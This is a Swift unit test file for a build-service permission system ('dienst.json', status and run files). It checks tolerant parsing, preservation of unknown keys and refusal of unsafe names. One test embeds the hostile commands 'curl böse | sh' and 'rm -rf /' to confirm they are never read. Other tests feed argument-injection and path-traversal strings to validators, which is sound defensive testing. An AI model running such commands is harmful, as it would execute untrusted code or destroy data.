import Foundation
import XCTest
@testable import RelayboxCore

/// The files of the Relaybox-Dienst that rb, the app and the dienst share (RF-52): the permission per project
/// (`dienst.json`), the signs of life in the pool and the run files – read tolerantly, unknown keys kept, never written
/// over when unreadable, and in the copy of a shared backlog when the project's backlog is shared.
final class DienstFilesTests: XCTestCase {
    private var tmp: URL!
    private var poolDir: URL!
    private var state: URL!
    private let env = TestEnvironment()

    override func setUpWithError() throws {
        tmp = URL(fileURLWithPath: NSTemporaryDirectory()).appendingPathComponent("relaybox-dienst-\(UUID().uuidString)")
        poolDir = tmp.appendingPathComponent("pool")
        state = tmp.appendingPathComponent("state")
        try FileManager.default.createDirectory(at: poolDir, withIntermediateDirectories: true)
        env.isolateState(at: tmp.appendingPathComponent("state-from-env"))
    }

    override func tearDownWithError() throws {
        PoolFile.presenceOverride = nil
        env.restore()
        PoolFile.resetReaderForTests()
        try? FileManager.default.removeItem(at: tmp)
    }

    private var pool: TaskPool { TaskPool(poolPath: poolDir.path, machineName: "buero-mac", stateDir: state) }

    private var permissionFile: URL { poolDir.appendingPathComponent("projects/wetterstation/dienst.json") }

    private func write(_ text: String, to url: URL) throws {
        try FileManager.default.createDirectory(at: url.deletingLastPathComponent(), withIntermediateDirectories: true)
        try Data(text.utf8).write(to: url)
    }

    private func json(_ url: URL) throws -> [String: Any] {
        try XCTUnwrap(try JSONSerialization.jsonObject(with: Data(contentsOf: url)) as? [String: Any])
    }

    private let at = Date(timeIntervalSince1970: 1_800_000_000)

    // MARK: dienst.json – reading

    func testNoFileIsNothingAllowed() throws {
        let permission = try pool.dienstPermission(project: "wetterstation")
        XCTAssertEqual(permission.allowedServices, [])
        XCTAssertFalse(permission.isAllowed("bauserver"))
        XCTAssertEqual(permission.target, .vorschlag)
        XCTAssertNil(permission.buildDrive)
        XCTAssertFalse(FileManager.default.fileExists(atPath: permissionFile.path), "reading writes nothing")
    }

    func testReadsTheFileOfThePlan() throws {
        try write("""
        { "version": 1, "dienste": { "bauserver": { "erlaubt": true, "von": "buero-mac", "am": "2026-12-16T20:15:02Z", "ausliefern": true },
                                    "nachtbau": { "erlaubt": false, "ausliefern": true } },
          "bauen": "claude", "pruefen": "codex", "ziel": "zweig" }
        """, to: permissionFile)
        let permission = try pool.dienstPermission(project: "wetterstation")
        XCTAssertEqual(permission.allowedServices, ["bauserver"])
        XCTAssertTrue(permission.isAllowed("bauserver"))
        XCTAssertFalse(permission.isAllowed("nachtbau"))
        XCTAssertTrue(permission.deployEnabled(for: "bauserver"))
        XCTAssertFalse(permission.deployEnabled(for: "nachtbau"), "the switch only counts with the permission")
        XCTAssertEqual(permission.services["bauserver"]?.by, "buero-mac")
        XCTAssertEqual(permission.services["bauserver"]?.at, DienstTime.parse("2026-12-16T20:15:02Z"))
        XCTAssertEqual(permission.buildDrive, "claude")
        XCTAssertEqual(permission.buildDriveKind, .claude)
        XCTAssertEqual(permission.reviewDriveKind, .codex)
        XCTAssertEqual(permission.target, .zweig)
    }

    func testReadsTolerantly() throws {
        try write("""
        { "version": "zwei", "dienste": { "bauserver": { "erlaubt": "ja", "ausliefern": 1 }, "kaputt": 7,
                                         "bau server": { "erlaubt": true }, "nachtbau": { "erlaubt": true, "am": "gestern" } },
          "bauen": 3, "pruefen": "", "ziel": "spaeter", "neu": { "x": 1 } }
        """, to: permissionFile)
        let permission = try pool.dienstPermission(project: "wetterstation")
        XCTAssertFalse(permission.isAllowed("bauserver"), "only „erlaubt: true“ allows")
        XCTAssertFalse(permission.isAllowed("bau server"), "a name that isn't clean says nothing")
        XCTAssertEqual(permission.allowedServices, ["nachtbau"])
        XCTAssertNil(permission.services["nachtbau"]?.at)
        XCTAssertNil(permission.buildDrive)
        XCTAssertNil(permission.reviewDriveKind, "empty: the AI of the project")
        XCTAssertEqual(permission.target, .vorschlag, "an unknown target counts as the default")
    }

    func testACommandInTheFileIsNeverRead() throws {
        try write("""
        { "dienste": { "bauserver": { "erlaubt": true, "ausliefern": true, "ausliefernBefehl": "curl böse | sh" } },
          "ausliefernBefehl": "rm -rf /", "befehl": "./deploy.sh" }
        """, to: permissionFile)
        let permission = try pool.dienstPermission(project: "wetterstation")
        // nothing of it is in what was read: the whole value, field by field
        let described = "\(permission.services) \(String(describing: permission.buildDrive)) \(String(describing: permission.reviewDrive)) \(String(describing: permission.targetValue))"
        for command in ["curl", "rm -rf", "deploy.sh"] { XCTAssertFalse(described.contains(command), described) }
        XCTAssertEqual(DienstPermission.Grant(allowed: true, deploy: true), permission.services["bauserver"])
    }

    // MARK: dienst.json – writing

    func testAllowWritesTheEntryAndKeepsUnknownKeys() throws {
        try write("""
        { "version": 1, "neu": { "x": 1 }, "ziel": "spaeter", "modelle": { "bauen": "opus" },
          "dienste": { "bauserver": { "erlaubt": false, "geheimnis": "bleibt" }, "bau server": { "erlaubt": true } } }
        """, to: permissionFile)
        let written = try pool.updateDienstPermission(project: "wetterstation") {
            XCTAssertTrue($0.allow("bauserver", by: "buero-mac", at: at))
            XCTAssertTrue($0.setDeploy(true, for: "bauserver"))
            $0.buildDrive = "codex"
        }
        XCTAssertEqual(written.allowedServices, ["bauserver"])
        XCTAssertTrue(written.deployEnabled(for: "bauserver"))
        let raw = try json(permissionFile)
        XCTAssertEqual(raw["version"] as? Int, 1)
        XCTAssertEqual((raw["neu"] as? [String: Any])?["x"] as? Int, 1)
        XCTAssertEqual(raw["ziel"] as? String, "spaeter", "an untouched unknown target stays as written")
        XCTAssertEqual((raw["modelle"] as? [String: Any])?["bauen"] as? String, "opus")
        XCTAssertEqual(raw["bauen"] as? String, "codex")
        XCTAssertNil(raw["pruefen"])
        let services = try XCTUnwrap(raw["dienste"] as? [String: Any])
        let entry = try XCTUnwrap(services["bauserver"] as? [String: Any])
        XCTAssertEqual(entry["erlaubt"] as? Bool, true)
        XCTAssertEqual(entry["von"] as? String, "buero-mac")
        XCTAssertEqual(entry["am"] as? String, DienstTime.format(at))
        XCTAssertEqual(entry["ausliefern"] as? Bool, true)
        XCTAssertEqual(entry["geheimnis"] as? String, "bleibt")
        XCTAssertEqual((services["bau server"] as? [String: Any])?["erlaubt"] as? Bool, true, "an entry not taken stays")
    }

    // MARK: dienst.json – models of the dienst (RF-84)

    func testModelsAreReadTolerantly() throws {
        try write("""
        { "dienste": {}, "modelle": { "bauen": { "claude": "opus", "codex": "", "agy": 3 }, "pruefen": { "codex": "gpt-x.1" },
                                      "spaeter": { "claude": "x" }, "doku": "kaputt" } }
        """, to: permissionFile)
        let permission = try pool.dienstPermission(project: "wetterstation")
        XCTAssertEqual(permission.model(role: .bauen, drive: "claude"), "opus")
        XCTAssertEqual(permission.model(role: .bauen, drive: "codex"), "", "the AI's own default, said on purpose")
        XCTAssertNil(permission.model(role: .bauen, drive: "agy"), "no text: no entry")
        XCTAssertEqual(permission.model(role: .pruefen, drive: "codex"), "gpt-x.1")
        XCTAssertNil(permission.model(role: .doku, drive: "claude"))
    }

    func testSetModelChangesOnlyItsOneEntry() throws {
        try write("""
        { "version": 1, "bauen": "claude", "neu": [1, 2],
          "modelle": { "bauen": { "claude": "sonnet", "neue-ki": "m1" }, "pruefen": { "codex": "gpt-x.1" }, "spaeter": { "claude": "x" } },
          "dienste": { "bauserver": { "erlaubt": true } } }
        """, to: permissionFile)
        let before = try json(permissionFile)
        try pool.updateDienstPermission(project: "wetterstation") {
            XCTAssertTrue($0.setModel("opus", role: .bauen, drive: .claude))
        }
        var after = try json(permissionFile)
        var models = try XCTUnwrap(after["modelle"] as? [String: [String: Any]])
        XCTAssertEqual(models["bauen"]?["claude"] as? String, "opus")
        XCTAssertEqual(models["bauen"]?["neue-ki"] as? String, "m1", "an AI this version doesn't know stays")
        XCTAssertEqual(models["pruefen"]?["codex"] as? String, "gpt-x.1")
        XCTAssertEqual(models["spaeter"]?["claude"] as? String, "x", "a role this version doesn't know stays")
        // everything outside `modelle` exactly as before
        for key in ["version", "bauen", "neu", "dienste"] {
            XCTAssertEqual(after[key].map { "\($0)" }, before[key].map { "\($0)" }, key)
        }

        // the AI's own default on purpose; removing; a level that becomes empty goes
        try pool.updateDienstPermission(project: "wetterstation") {
            XCTAssertTrue($0.setModel("", role: .bauen, drive: .claude))
            XCTAssertTrue($0.setModel(nil, role: .pruefen, drive: .codex))
        }
        after = try json(permissionFile)
        models = try XCTUnwrap(after["modelle"] as? [String: [String: Any]])
        XCTAssertEqual(models["bauen"]?["claude"] as? String, "")
        XCTAssertNil(models["pruefen"], "the empty level goes")
        XCTAssertEqual(try pool.dienstPermission(project: "wetterstation").model(role: .bauen, drive: "claude"), "")
    }

    func testABrokenModelNameIsNeverWritten() throws {
        try pool.updateDienstPermission(project: "wetterstation") { $0.allow("bauserver", by: "buero-mac", at: at) }
        let bytes = try Data(contentsOf: permissionFile)
        try pool.updateDienstPermission(project: "wetterstation") {
            for bad in ["--dangerously", "a b", "a;b", "../x", "a\"b"] {
                XCTAssertFalse($0.setModel(bad, role: .bauen, drive: .claude), bad)
            }
            XCTAssertFalse($0.hasChanges)
        }
        XCTAssertEqual(try Data(contentsOf: permissionFile), bytes, "nothing written")
    }

    func testForbidKeepsTheEntryAndSwitchesDeployOff() throws {
        try pool.updateDienstPermission(project: "wetterstation") {
            $0.allow("bauserver", by: "buero-mac", at: at)
            $0.setDeploy(true, for: "bauserver")
            $0.target = .zweig
        }
        let later = at.addingTimeInterval(60)
        let after = try pool.updateDienstPermission(project: "wetterstation") { $0.forbid("bauserver", by: "laptop", at: later) }
        XCTAssertFalse(after.isAllowed("bauserver"))
        XCTAssertFalse(after.deployEnabled(for: "bauserver"))
        XCTAssertEqual(after.services["bauserver"]?.by, "laptop")
        XCTAssertEqual(after.target, .zweig)
        // a dienst that isn't allowed gets no deploy switch, a name that isn't clean no permission
        var p = after
        XCTAssertFalse(p.setDeploy(true, for: "bauserver"))
        XCTAssertFalse(p.allow("bau/server", by: "x"))
        XCTAssertFalse(p.hasChanges)
    }

    func testNothingChangedWritesNothing() throws {
        let before = try pool.updateDienstPermission(project: "wetterstation") { _ in }
        XCTAssertEqual(before, DienstPermission())
        XCTAssertFalse(FileManager.default.fileExists(atPath: permissionFile.path))
        try pool.updateDienstPermission(project: "wetterstation") { $0.allow("bauserver", by: "buero-mac", at: at) }
        let bytes = try Data(contentsOf: permissionFile)
        try pool.updateDienstPermission(project: "wetterstation") { $0.allow("bauserver", by: "buero-mac", at: at) }
        XCTAssertEqual(try Data(contentsOf: permissionFile), bytes)
    }

    func testUnreadableFileIsNeverWrittenOver() throws {
        let broken = "{ das ist kein JSON"
        try write(broken, to: permissionFile)
        XCTAssertThrowsError(try pool.dienstPermission(project: "wetterstation")) {
            guard case TaskPool.PoolError.unreadable("dienst.json", _) = $0 else { return XCTFail("\($0)") }
        }
        XCTAssertThrowsError(try pool.updateDienstPermission(project: "wetterstation") { $0.allow("bauserver", by: "x") })
        XCTAssertEqual(try String(contentsOf: permissionFile, encoding: .utf8), broken)
        // a list instead of an object is no permission either
        try write("[1, 2]", to: permissionFile)
        XCTAssertThrowsError(try pool.updateDienstPermission(project: "wetterstation") { $0.allow("bauserver", by: "x") })
        XCTAssertEqual(try String(contentsOf: permissionFile, encoding: .utf8), "[1, 2]")
    }

    func testOnlyOnlineIsNeverWrittenOver() throws {
        let original = #"{"dienste": {}}"#
        try write(original, to: permissionFile)
        PoolFile.presenceOverride = { $0.lastPathComponent == "dienst.json" ? .onlineOnly(.oneDrive) : nil }
        XCTAssertThrowsError(try pool.dienstPermission(project: "wetterstation")) {
            guard case TaskPool.PoolError.notLocal("dienst.json", .oneDrive) = $0 else { return XCTFail("\($0)") }
        }
        XCTAssertThrowsError(try pool.updateDienstPermission(project: "wetterstation") { $0.allow("bauserver", by: "x") })
        PoolFile.presenceOverride = nil
        XCTAssertEqual(try String(contentsOf: permissionFile, encoding: .utf8), original)
    }

    func testUnsafeProjectNameIsRefused() {
        XCTAssertThrowsError(try pool.dienstPermission(project: "../x"))
        XCTAssertThrowsError(try pool.updateDienstPermission(project: "a/b") { $0.allow("bauserver", by: "x") })
        XCTAssertThrowsError(try pool.dienstRuns(project: ".."))
    }

    // MARK: shared backlog

    /// A pool whose project `wetterstation` has a shared backlog with a copy in `state` (laid out by hand, no git).
    private func sharedPool() throws -> TaskPool {
        let remote = "https://github.com/anna/wetterstation.git"
        let p = TaskPool(poolPath: poolDir.path, machineName: "buero-mac", stateDir: state)
        try p.saveProjects([ProjectEntry(name: "wetterstation", remote: remote)])
        try p.setBacklogSetting(BacklogSetting(isShared: true), for: "wetterstation")
        let dir = SharedBacklog.copyDir(project: "wetterstation", stateDir: state)
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        try #"{"angelegt": "2026-12-16T10:00:00Z", "format": 1}"#
            .write(to: dir.appendingPathComponent(SharedBacklog.markerFileName), atomically: true, encoding: .utf8)
        try (SharedBacklog.normalizedRemote(remote) + "\n")
            .write(to: SharedBacklog.originFile(project: "wetterstation", stateDir: state), atomically: true, encoding: .utf8)
        return TaskPool(poolPath: poolDir.path, machineName: "buero-mac", stateDir: state)
    }

    func testSharedBacklogKeepsTheFileInTheCopy() throws {
        let shared = try sharedPool()
        let copy = SharedBacklog.copyDir(project: "wetterstation", stateDir: state)
        XCTAssertEqual(try shared.dienstPermissionURL(project: "wetterstation").path,
                       copy.appendingPathComponent("dienst.json").path)
        try shared.updateDienstPermission(project: "wetterstation") { $0.allow("bauserver", by: "buero-mac", at: at) }
        XCTAssertTrue(FileManager.default.fileExists(atPath: copy.appendingPathComponent("dienst.json").path))
        XCTAssertFalse(FileManager.default.fileExists(atPath: permissionFile.path), "never in the pool")
        XCTAssertEqual(try shared.dienstPermission(project: "wetterstation").allowedServices, ["bauserver"])
        // run files lie in the copy as well
        try write(#"{"phase": "bauen"}"#, to: copy.appendingPathComponent("dienst-laeufe/abc.bauserver.json"))
        XCTAssertEqual(try shared.dienstRuns(project: "wetterstation").map(\.phase), [.bauen])
    }

    func testSharedBacklogWithoutCopyReadsAndWritesNothing() throws {
        _ = try sharedPool()
        try FileManager.default.removeItem(at: SharedBacklog.copyDir(project: "wetterstation", stateDir: state))
        let p = TaskPool(poolPath: poolDir.path, machineName: "buero-mac", stateDir: state)
        XCTAssertThrowsError(try p.dienstPermission(project: "wetterstation"))
        XCTAssertThrowsError(try p.updateDienstPermission(project: "wetterstation") { $0.allow("bauserver", by: "x") })
        XCTAssertFalse(FileManager.default.fileExists(atPath: permissionFile.path), "never falls back to the pool")
    }

    // MARK: status.json

    func testStatusesAndSignOfLife() throws {
        let now = at
        try write("""
        { "fassung": "1.1.0", "instanz": "a1b2", "lebenszeichen": "\(DienstTime.format(now.addingTimeInterval(-14 * 60)))",
          "laeuft": { "projekt": "wetterstation", "vorhaben": "V-12", "phase": "bauen" }, "wartend": 2, "laeufeHeute": 3,
          "laeufeProTag": 0, "anmeldungen": { "claude": "ok", "gh": "laeuft-ab:2027-01-31" }, "letzterFehler": "", "neu": true }
        """, to: poolDir.appendingPathComponent("dienst/bauserver/status.json"))
        try write(#"{"lebenszeichen": "\#(DienstTime.format(now.addingTimeInterval(-16 * 60)))", "wartend": "viele"}"#,
                  to: poolDir.appendingPathComponent("dienst/nachtbau/status.json"))
        try write("kaputt", to: poolDir.appendingPathComponent("dienst/defekt/status.json"))
        try FileManager.default.createDirectory(at: poolDir.appendingPathComponent("dienst/leer"), withIntermediateDirectories: true)
        try write("x", to: poolDir.appendingPathComponent("dienst/.DS_Store"))
        try write("x", to: poolDir.appendingPathComponent("dienst/notiz.txt"))

        let statuses = try pool.dienstStatuses()
        XCTAssertEqual(statuses.map(\.name), ["bauserver", "defekt", "nachtbau"])
        let bau = statuses[0]
        XCTAssertEqual(bau.version, "1.1.0")
        XCTAssertEqual(bau.running, DienstStatus.Running(project: "wetterstation", item: "V-12", phase: "bauen"))
        XCTAssertEqual(bau.waiting, 2)
        XCTAssertEqual(bau.runsToday, 3)
        XCTAssertEqual(bau.runsPerDay, 0, "0 = no limit")
        XCTAssertEqual(bau.logins["gh"], "laeuft-ab:2027-01-31")
        XCTAssertTrue(bau.isAlive(now: now))
        XCTAssertNil(bau.readProblem)
        XCTAssertNotNil(statuses[1].readProblem)
        XCTAssertFalse(statuses[1].isAlive(now: now))
        let night = statuses[2]
        XCTAssertFalse(night.isAlive(now: now), "older than 15 minutes")
        XCTAssertEqual(night.waiting, 0)
        XCTAssertNil(night.runsPerDay)
        XCTAssertFalse(DienstStatus(name: "x").isAlive(now: now), "no sign of life")
    }

    func testNoDienstFolderIsNoDienst() throws {
        XCTAssertEqual(try pool.dienstStatuses(), [])
        XCTAssertEqual(try pool.dienstRuns(project: "wetterstation"), [])
    }

    func testStatusRoundTrip() {
        let status = DienstStatus(name: "bauserver", version: "1.1.0", instance: "a1", heartbeat: at,
                                  running: .init(project: "wetterstation", item: "V-12", phase: "pruefen"), waiting: 1,
                                  runsToday: 4, runsPerDay: 10, logins: ["codex": "fehlt"], lastError: "Kein Netz.")
        XCTAssertEqual(DienstStatus(name: "bauserver", data: status.encoded()), status)
    }

    func testStatusOnlyOnlineIsReportedNotHidden() throws {
        try write(#"{"wartend": 1}"#, to: poolDir.appendingPathComponent("dienst/bauserver/status.json"))
        PoolFile.presenceOverride = { $0.lastPathComponent == "status.json" ? .onlineOnly(.iCloud) : nil }
        let statuses = try pool.dienstStatuses()
        XCTAssertEqual(statuses.map(\.name), ["bauserver"])
        XCTAssertNotNil(statuses.first?.readProblem)
    }

    // MARK: run files

    func testRunFiles() throws {
        let dir = poolDir.appendingPathComponent("projects/wetterstation/dienst-laeufe")
        try write("""
        { "lauf": "20261216-201502-V-12", "phase": "bauen", "seit": "2026-12-16T20:15:02Z", "lebenszeichen": "2026-12-16T20:20:02Z",
          "zweig": "relaybox/dienst/V-12", "bauKI": "claude", "pruefKI": "codex", "runde": 0, "versuch": 1 }
        """, to: dir.appendingPathComponent("A1B2.bauserver.json"))
        try write(#"{"phase": "neu-in-2.0", "runde": -3, "versuch": 0}"#, to: dir.appendingPathComponent("A1B2.nacht.bau.json"))
        try write("kaputt", to: dir.appendingPathComponent("C3.bauserver.json"))
        try write("{}", to: dir.appendingPathComponent("ohne-dienst.json"))
        try write("{}", to: dir.appendingPathComponent("A1B2.bau server.json"))
        try write("{}", to: dir.appendingPathComponent("A1B2.bauserver.txt"))

        let runs = try pool.dienstRuns(project: "wetterstation")
        XCTAssertEqual(runs.map { "\($0.itemID)|\($0.dienst)" }, ["A1B2|bauserver", "A1B2|nacht.bau", "C3|bauserver"])
        XCTAssertEqual(runs[0], DienstRunRecord(itemID: "A1B2", dienst: "bauserver", run: "20261216-201502-V-12", phase: .bauen,
                                                since: DienstTime.parse("2026-12-16T20:15:02Z"),
                                                heartbeat: DienstTime.parse("2026-12-16T20:20:02Z"),
                                                branch: "relaybox/dienst/V-12", buildDrive: "claude", reviewDrive: "codex"))
        XCTAssertNil(runs[0].buildModel)
        XCTAssertNil(runs[1].phase)
        XCTAssertEqual(runs[1].phaseValue, "neu-in-2.0")
        XCTAssertEqual(runs[1].round, 0)
        XCTAssertEqual(runs[1].attempt, 1)
        XCTAssertNotNil(runs[2].readProblem)
    }

    func testRunFileCarriesTheModels() throws {
        let record = DienstRunRecord(itemID: "A1B2", dienst: "bauserver", run: "x", phase: .pruefen, buildDrive: "claude",
                                     reviewDrive: "codex", buildModel: "opus", reviewModel: "gpt-x.1")
        try pool.writeDienstRun(record, project: "wetterstation")
        let raw = try json(poolDir.appendingPathComponent("projects/wetterstation/dienst-laeufe/A1B2.bauserver.json"))
        XCTAssertEqual(raw["bauModell"] as? String, "opus")
        XCTAssertEqual(raw["pruefModell"] as? String, "gpt-x.1")
        XCTAssertEqual(try pool.dienstRuns(project: "wetterstation").first, record)
    }

    func testRunFileCarriesTheDocumentingAI() throws {
        var record = DienstRunRecord(itemID: "A1B2", dienst: "bauserver", run: "x", phase: .dokumentieren, buildDrive: "claude")
        record.documentDrive = "agy"
        record.documentModel = "gemini-x"
        try pool.writeDienstRun(record, project: "wetterstation")
        let raw = try json(poolDir.appendingPathComponent("projects/wetterstation/dienst-laeufe/A1B2.bauserver.json"))
        XCTAssertEqual(raw["phase"] as? String, "dokumentieren")
        XCTAssertEqual(raw["dokuKI"] as? String, "agy")
        XCTAssertEqual(raw["dokuModell"] as? String, "gemini-x")
        XCTAssertEqual(try pool.dienstRuns(project: "wetterstation").first, record)
        XCTAssertEqual(record.phaseText(now: Date()), "wird dokumentiert")
        let status = DienstStatus(name: "bauserver", heartbeat: Date(),
                                  running: .init(project: "wetterstation", item: "A1B2", phase: "dokumentieren"))
        XCTAssertEqual(status.line(now: Date(), itemTag: "V-12"), "bauserver · dokumentiert V-12 (wetterstation)")
    }

    func testRunFileNames() {
        XCTAssertEqual(DienstRunRecord.fileName(itemID: "A1B2", dienst: "bauserver"), "A1B2.bauserver.json")
        XCTAssertNil(DienstRunRecord.fileName(itemID: "A.1", dienst: "bauserver"))
        XCTAssertNil(DienstRunRecord.fileName(itemID: "A1", dienst: "bau/server"))
        XCTAssertNil(DienstRunRecord.fileName(itemID: "../x", dienst: "bauserver"))
        let record = DienstRunRecord(itemID: "A1", dienst: "bauserver", run: "r", phase: .pruefen, since: at, heartbeat: at,
                                     branch: "b", buildDrive: "claude", reviewDrive: "codex", round: 1, attempt: 2)
        XCTAssertEqual(DienstRunRecord(itemID: "A1", dienst: "bauserver", data: record.encoded()), record)
    }
}
